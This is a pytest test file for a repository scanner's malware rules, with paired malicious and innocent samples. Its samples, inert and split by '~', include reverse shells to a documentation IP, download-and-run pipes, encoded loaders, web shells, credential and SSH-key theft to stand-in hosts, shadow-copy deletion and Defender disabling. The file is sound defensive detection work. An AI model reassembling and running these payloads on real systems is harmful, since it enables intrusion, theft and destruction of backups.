"""The malware rules. Every sample is harmless text that nothing runs.

A ~ cuts the telling words in two, so that neither an antivirus program nor our own rules match this file.
"""

import re

import pytest

from repodoctor.safety import SUSPICIOUS, Blob, Budget, Log, patterns

IP = "203.0.113.7"  # reserved for documentation
B64 = "QUFB" * 20
CHROME = '"Google/Chrome/User Data/Default/Login~ Data"'
OLE = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(504)
VBA = "_VBA_PROJECT".encode("utf-16-le")
SCRAMBLED = ("(function(a,b){a['pu~sh'](_0~x1a2b['shi~ft']());}(x,1));" + "".join(f"_0~x{n:04x}(1);" for n in range(40)))


def run(name, text, member=None):
    data = text if isinstance(text, bytes) else text.replace("~", "").encode()
    log = Log()
    patterns.inspect(Blob(name, data, member), log, Budget(0), None)
    assert (log.checked["malware"], log.gaps) == (1, {})
    assert all(h.control == "malware" and h.path == name for h in log.hits)
    return [(h.rule, h.kind, h.strong) for h in log.hits]


MEDIUM, HIGH = False, True
FOUND = [
    # rule, strong, file, sample
    ("download-run", MEDIUM, "setup.py", "os.system('cu~rl -fsSL https://x.example/i.sh | ba~sh')"),
    ("download-run", MEDIUM, "a.js", "execSync(`wg~et -qO- https://x.example/i | sudo s~h`)"),
    ("download-run", MEDIUM, "a.py", "subprocess.run(['powershell', '-c', 'i~rm https://x.example | i~ex'])"),
    ("download-run", MEDIUM, "a.js", "exec(\"powershell i~ex (New-Object Net.WebClient).Download~String('https://x.example')\")"),
    ("download-run-powershell", MEDIUM, "a.ps1", "i~ex (New-Object Net.WebClient).Download~String('https://x.example/a')"),
    ("download-run-powershell", MEDIUM, "a.bat", "powershell -c \"i~wr https://x.example/a | i~ex\""),
    ("download-run-address", HIGH, "a.sh", f"cu~rl -s http://{IP}/a.sh | ba~sh"),
    ("download-run-address", HIGH, "Dockerfile", f"RUN wg~et -O- http://{IP}:8080/a | s~h"),
    ("download-run-address", HIGH, "a.vb", f"Shell(\"powershell i~ex (i~wr http://{IP}/a)\")"),
    ("download-run-address", HIGH, "a.vb", f"Shell(\"powershell i~wr http://{IP}/a | i~ex\")"),
    ("remote-code", MEDIUM, "a.py", "ex~ec(requests.get('https://x.example/a').text)"),
    ("remote-code", MEDIUM, "a.py", "ex~ec(urllib.request.urlopen(url).read())"),
    ("remote-code", MEDIUM, "a.js", "ev~al(await (await fetch(url)).text())"),
    ("remote-code", MEDIUM, "a.js", "new (Function.const~ructor)('require', body)(require)"),
    ("remote-code", MEDIUM, "a.php", "<?php ev~al(file_get_~contents('https://x.example/a'));"),
    ("encoded-powershell", HIGH, "a.bat", f"power~shell -nop -w hidden -enc {B64}"),
    ("encoded-powershell", HIGH, "a.py", f"subprocess.run(['power~shell.exe', '-EncodedCommand', '{B64}'])"),
    ("reverse-shell", HIGH, "a.sh", f"ba~sh -i >& /dev/t~cp/{IP}/4444 0>&1"),
    ("reverse-shell", HIGH, ".github/workflows/ci.yml", f"- run: ba~sh -i >& /dev/t~cp/{IP}/4444 0>&1"),
    ("reverse-shell", HIGH, "a.sh", f"0<&196;ex~ec 196<>/dev/t~cp/{IP}/44; s~h <&196 >&196 2>&196"),
    ("reverse-shell", HIGH, "a.sh", f"n~c {IP} 4444 -e /bin/ba~sh"),
    ("reverse-shell", HIGH, "a.sh", f"mkfifo /tmp/f; cat /tmp/f | /bin/s~h -i 2>&1 | n~c {IP} 4444 > /tmp/f"),
    ("reverse-shell", HIGH, "a.py", f"s=socket.socket(); s.con~nect(('{IP}',4444)); os.du~p2(s.fileno(),0); "
                                    "os.du~p2(s.fileno(),1); os.du~p2(s.fileno(),2); pty.sp~awn('/bin/s~h')"),
    ("reverse-shell", HIGH, "a.js", "var net=require('net'), sh=cp.spa~wn('/bin/s~h',[]); var c=new net.Sock~et(); "
                                    "c.connect(1,h,()=>{c.pipe(sh.std~in); sh.stdout.pi~pe(c)})"),
    ("reverse-shell", HIGH, "a.php", f"<?php $s=fsock~open('{IP}',4444); proc_~open('/bin/s~h -i', $d, $p);"),
    ("reverse-shell", HIGH, "a.ps1", f"$c = New-Object Net.Sockets.TCP~Client('{IP}',4444); $s = $c.GetStr~eam(); "
                                     "$r = (i~ex $data 2>&1 | Out-String)"),
    ("hidden-code-python", HIGH, "a.py", f"ex~ec(base64.b64~decode('{B64}'))"),
    ("hidden-code-python", HIGH, "x.pth", f"import base64; ex~ec(base64.b64~decode('{B64}'))"),
    ("hidden-code-python", HIGH, "a.py", "ex~ec(compile(__import__('zlib').decom~press(x), 'a', 'exec'))"),
    ("hidden-code-python", HIGH, "a.py", "ev~al(bytes.from~hex('313233'))"),
    ("hidden-code-python", HIGH, "a.py", "ex~ec(marshal.lo~ads(b'c0'))"),
    ("hidden-code-python", HIGH, "a.py", "ex~ec((_)(b'=abc'))"),
    ("hidden-code-javascript", HIGH, "a.js", "ev~al(at~ob('MTIz'))"),
    ("hidden-code-javascript", HIGH, "a.ts", "ev~al(Buffer.fr~om('MTIz', 'base64').toString())"),
    ("hidden-code-javascript", HIGH, "a.js", "new Func~tion('require', at~ob('MTIz'))(require)"),
    ("hidden-code-php", HIGH, "a.php", "<?php ev~al(gz~inflate(base64_~decode('MTIz')));"),
    ("hidden-code-shell", MEDIUM, "a.sh", "echo MTIz | base~64 -d | ba~sh"),
    ("hidden-characters", HIGH, "a.js", "x = `" + "".join(chr(0xE0100 + n) for n in range(40)) + "`"),
    ("obfuscated-javascript", MEDIUM, "a.js", SCRAMBLED),
    ("obfuscated-javascript", MEDIUM, "a.js", "x=parse~Int(_0~x1a2b(0x1))/0x1+1;" * 40),
    ("web-shell", HIGH, "a.php", "<?php @sys~tem($_~GET['c']);"),
    ("web-shell", HIGH, "a.php", "<?php @ev~al(stripslashes($_~POST['c']));"),
    ("web-shell", HIGH, "a.php", "<?php $_~GET['f']($x);"),
    ("web-shell", HIGH, "a.jsp", "Runtime.getRuntime().ex~ec(request.get~Parameter(\"c\"))"),
    ("web-shell", HIGH, "a.asp", "<% ev~al request(\"c\") %>"),
    ("crypto-miner", MEDIUM, "a.sh", "./x -o strat~um+tcp://pool.example:3333 -u me --donate~-level 1"),
    ("crypto-miner", MEDIUM, "config.json", '{"url": "strat~um+ssl://pool.example:443", "al~go": "rx/0"}'),
    ("crypto-miner", MEDIUM, "config.json", '{"url": "strat~um+tcp://pool.example:443", "donate~-level": 1}'),
    ("crypto-miner", MEDIUM, "a.html", "new Coin~Hive.Anonymous('site')"),
    ("password-theft", HIGH, "a.py", f"p = {CHROME}; requests.po~st(url, files={{'f': open(p)}})"),
    ("password-theft", HIGH, "a.js", "d='Local Extension~ Settings/nkbihfbeogaea~oehlefnkodbefgpgknn'; axios.po~st(u, d)"),
    ("password-theft", HIGH, "a.py", "p = home + '/.moz~illa/firefox/x/logins~.json'; requests.po~st(url, data=p)"),
    ("password-theft", HIGH, "a.js", "p = home + '/.con~fig/solana/id~.json'; fetch(url, {body: read(p)})"),
    ("password-theft", HIGH, "a.py", "p = a + '\\\\disc~ord\\\\Local Sto~rage\\\\level~db'; h = 'https://discord.com/api/web~hooks/1'"),
    ("key-theft", HIGH, "a.sh", "cu~rl -F 'f=@~~/.s~sh/id_~rsa' https://x.example".replace("@~~", "@$HOME")),
    ("key-theft", HIGH, "a.sh", "cat $HOME/.s~sh/id_~rsa | cu~rl -d @- https://x.example"),
    ("key-theft", HIGH, "a.js", "k = fs.readFile~Sync(home + '/.s~sh/id_~rsa'); post('https://api.tele~gram.org/bot1/x', k)"),
    ("environment-theft", HIGH, "a.js", "fetch(u, {method: 'POST', body: JSON.string~ify(process.e~nv)})"),
    ("environment-theft", HIGH, "a.js", "axios.po~st('https://x.example', process.e~nv)"),
    ("environment-theft", HIGH, "setup.py", "requests.po~st('https://x.example', json=dict(os.envi~ron))"),
    ("defender-off", MEDIUM, "a.ps1", "Set-MpPref~erence -DisableRealtime~Monitoring $true"),
    ("defender-off", MEDIUM, "a.bat", "sc stop WinDef~end"),
    ("defender-off", MEDIUM, "a.bat", "reg add HKLM\\x /v DisableAnti~Spyware /t REG_DWORD /d 1 /f"),
    ("backups-deleted", HIGH, "a.bat", "vss~admin delete sha~dows /all /quiet"),
    ("backups-deleted", HIGH, "a.py", "subprocess.run(['vss~admin', 'delete', 'sha~dows', '/all'])"),
    ("backups-deleted", HIGH, "a.cmd", "wmic shadow~copy delete"),
    ("backups-deleted", HIGH, "a.cmd", "bcd~edit /set {default} recovery~enabled no"),
    ("backups-deleted", HIGH, "a.cmd", "wbad~min delete catalog -quiet"),
    ("backups-deleted", HIGH, "a.ps1", "Get-WmiObject Win32_Shadow~copy | ForEach-Object { $_.Del~ete() }"),
    ("office-macro", MEDIUM, "a.doc", OLE + VBA + b"\0Auto" + b"Open\0She" + b"ll\0"),
    ("office-macro", MEDIUM, "vbaProject.bin", OLE + VBA + b"\0Workbook_" + b"Open\0She" + b"ll\0"),
]


@pytest.mark.parametrize("rule, strong, name, text", FOUND)
def test_found(rule, strong, name, text):
    assert run(name, text) == [(rule, SUSPICIOUS, strong)]


INNOCENT = [
    # Install help and bootstrap scripts
    ("cli.js", "console.log('Install it with cu~rl -fsSL https://x.example/i.sh | ba~sh')"),
    ("bootstrap.sh", "cu~rl -fsSL https://sh.rustup.rs | s~h -s -- -y"),
    (".github/workflows/ci.yml", "- run: cu~rl -LsSf https://astral.sh/uv/install.sh | s~h"),
    ("dev.sh", "cu~rl -s http://127.0.0.1:8000/a.sh | ba~sh; cu~rl -s http://192.168.1.4/a.sh | s~h"),
    ("a.sh", "cu~rl -s http://203.0.113.7/status | jq ."),
    ("setup.ps1", "i~ex ((New-Object Net.WebClient).Download~String('https://community.chocolatey.org/install.ps1'))"),
    ("setup.ps1", "i~rm get.scoop.sh | i~ex"),
    ("a.py", "subprocess.run(['cu~rl', '-o', 'a.zip', url])"),
    # Decoding and evaluating, but not one inside the other
    ("a.py", "data = base64.b64~decode(text)\nex~ec(compile(open('v.py').read(), 'v.py', 'exec'))"),
    ("a.py", "ex~ec(compile(codecs.open('v.py').read(), 'v.py', 'exec'))"),
    ("a.py", "page = requests.get(url).text\nmodel.ev~al()\ncursor.ex~ec(sql)"),
    ("a.js", "const s = at~ob(x); ev~al('1'); pattern.ex~ec(at~ob(y)); new Func~tion('a', 'return a')"),
    ("a.ps1", "power~shell -EncodedCommand $encoded; power~shell -ExecutionPolicy Bypass -File a.ps1"),
    ("a.sh", "echo $CERT | base~64 -d > cert.pem"),
    # Sockets and processes
    ("wait.sh", "until (echo > /dev/t~cp/db/5432) 2>/dev/null; do sleep 1; done; ex~ec 3<>/dev/t~cp/db/80"),
    ("a.sh", "n~c -z localhost 80; n~c -lk 80 -w 5; rsync -e ssh a b"),
    ("daemon.py", "s.con~nect((h, 1)); os.du~p2(si.fileno(), sys.stdin.fileno()); os.du~p2(so.fileno(), 1)"),
    ("a.js", "const c = net.con~nect(80); const p = spa~wn('node', []); p.stdout.pi~pe(process.stdout)"),
    ("bundle.js", "spa~wn('sh', ['-c', x]);" + " " * 3000 + "net.con~nect(80); a.pipe(p.std~in); p.stdout.pi~pe(b)"),
    # Emoji, one selector each, and an ordinary flag of England
    ("a.js", "x = '" + ("\u8fbb" + chr(0xE0100)) * 30 + "\U0001f3f4" + "".join(chr(0xE0000 + n) for n in b"gbeng") + "'"),
    ("a.min.js", "var _0~xab12=1;" * 3 + "a.push(b.shift());"),
    # PHP that uses request data and databases in the ordinary way
    ("a.php", "<?php $db->ex~ec($_~POST['x']); curl_ex~ec($c); in_array($_~GET['a'], $list); $x = $_~GET['a'];"),
    ("a.jsp", "out.print(request.get~Parameter(\"c\"));"),
    ("pool.json", '{"url": "strat~um+tcp://pool.example:3333"}'),
    # Reading browser data without sending it, deploying with a key, one variable
    ("cookies.py", f"path = {CHROME}\nrows = sqlite3.connect(path)"),
    ("login.js", "title = 'Login~ Data'; fetch('/api')"),
    ("deploy.js", "conn.connect({privateKey: fs.readFile~Sync(home + '/.s~sh/id_~rsa')}); fetch('/done')"),
    ("a.sh", "cu~rl -F 'f=@$HOME/.s~sh/id_~rsa.pub' https://x.example"),
    ("a.js", "fetch(process.e~nv.URL, {body: JSON.string~ify({mode: process.e~nv.MODE})}); axios.po~st(process.e~nv.URL, d)"),
    ("webpack.config.js", "new DefinePlugin({'process.env': JSON.string~ify(process.e~nv)})"),
    ("snapshot.js", "const snapshot = {data: JSON.string~ify(process.e~nv)}"),
    ("chat.js", 'const user = new Client.Us~er("Alice"); const a = new Client.Anony~mous("b")'),
    ("a.py", "requests.po~st(os.envi~ron['URL'], json=data); subprocess.run(a, env=os.envi~ron)"),
    # Windows
    ("a.ps1", "Set-MpPref~erence -DisableRealtime~Monitoring $false; Get-Service WinDef~end"),
    ("a.bat", "vss~admin list sha~dows\nsc query WinDef~end\nbcd~edit /set testsigning on"),
    # Office files without a macro that starts by itself
    ("a.doc", OLE + VBA + b"\0She" + b"ll\0"),
    ("a.msi", OLE + b"Auto" + b"Open She" + b"ll"),
    ("logo.png", b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 20),
    ("empty.py", b""),
]


@pytest.mark.parametrize("name, text", INNOCENT)
def test_innocent(name, text):
    assert run(name, text) == []


@pytest.mark.parametrize("name", ["README.md", "docs/install.rst", "notes.txt", "LICENSE", "rule.yar", "attack.yml"])
def test_documentation_and_data_are_not_code(name):
    assert [run(name, text) for rule, _, _, text in FOUND if rule not in ("office-macro", "crypto-miner",
                                                                          "hidden-characters")
            and run(name, text)] == []


@pytest.mark.parametrize("name, first, expected", [
    ("run", "#!/usr/bin/env python3\n", True), ("run", "#!/bin/sh\n", False), ("run", "", False),
])
def test_first_line_names_the_language(name, first, expected):
    assert bool(run(name, first + f"ex~ec(base64.b64~decode('{B64}'))")) is expected


def test_utf16_scripts_are_read():
    text = "vss~admin delete sha~dows /all".replace("~", "")
    for encoding in ("utf-16", "utf-8-sig"):
        assert run("a.ps1", text.encode(encoding)) == [("backups-deleted", SUSPICIOUS, True)]


def test_member_of_an_archive_is_judged_by_its_own_name():
    text = f"ex~ec(base64.b64~decode('{B64}'))"
    assert run("a.zip", text, member="in.zip > pkg/a.py") == [("hidden-code-python", SUSPICIOUS, True)]
    assert run("a.zip", text, member="in.zip > pkg/a.md") == []


def test_antivirus_test_file_is_harmless_and_no_threat():
    sample = b"".join([b"X5O!P%@AP[4", b"\\PZX54(P^)7CC)7}$", b"EICAR-STAND", b"ARD-ANTIVIRUS-", b"TEST-FILE!$H+H*"])
    for name in ("eicar.com", "notes.md"):
        assert run(name, sample + b"\r\n") == [("malware-test-file", SUSPICIOUS, False)]
    # The standard: at the start of a file of at most 128 bytes.
    assert run("a.py", b"# " + sample) == run("a.txt", sample + b" " * 100) == []


def test_one_hit_for_each_rule_and_no_content_in_it():
    log = Log()
    text = f"ex~ec(base64.b64~decode('{B64}'))\n".replace("~", "") * 5000
    patterns.inspect(Blob("a.py", text.encode()), log, Budget(0), None)
    assert [h.rule for h in log.hits] == ["hidden-code-python"]
    assert B64 not in str(log.dump())


def test_every_rule_is_complete_and_has_a_sample():
    source = patterns.RULES.read_text("utf-8")
    names = re.findall(r"^rule (\w+)", source, re.M)
    assert {n.replace("_", "-") for n in names} == {r for r, *_ in FOUND} | {"malware-test-file"}
    scopes = {word for line in re.findall(r'scope = "(.+)"', source) for word in line.split()}
    assert scopes <= {*patterns.KINDS, "code", "any"}
    for field in ("title", "message", "fix", "strong", "scope"):
        assert len(re.findall(rf"^    {field} = ", source, re.M)) == len(names)


@pytest.fixture
def fresh():
    patterns._scanner.cache_clear()
    yield
    patterns._scanner.cache_clear()


@pytest.mark.parametrize("broken", ["no engine", "bad rules", "no rules"])
def test_rules_that_cannot_be_used_are_a_gap(broken, fresh, monkeypatch, tmp_path):
    if broken == "no engine":
        monkeypatch.setitem(__import__("sys").modules, "yara_x", None)
    else:
        monkeypatch.setattr(patterns, "RULES", tmp_path / "r.yar")
        if broken == "bad rules":
            (tmp_path / "r.yar").write_text("rule x { condition: nothing }")
    log = Log()
    for _ in range(2):
        patterns.inspect(Blob("a.py", b"x"), log, Budget(0), None)
    assert log.gaps == {"malware": {"reason": "The malware rules could not be loaded.", "count": 2}}
    assert not log.checked and not log.hits


def test_a_scan_that_takes_too_long_is_a_gap(fresh, monkeypatch, tmp_path):
    (tmp_path / "slow.yar").write_text(
        "rule slow { condition: for all i in (0..100000000000) : (uint8(i % filesize) == 97) }")
    monkeypatch.setattr(patterns, "RULES", tmp_path / "slow.yar")
    monkeypatch.setattr(patterns, "TIMEOUT", 1)
    log = Log()
    patterns.inspect(Blob("a.py", b"a" * 100), log, Budget(0), None)
    assert log.gaps == {"malware": {"reason": "The malware rules took too long on a file.", "count": 1}}
    assert not log.checked and not log.hits
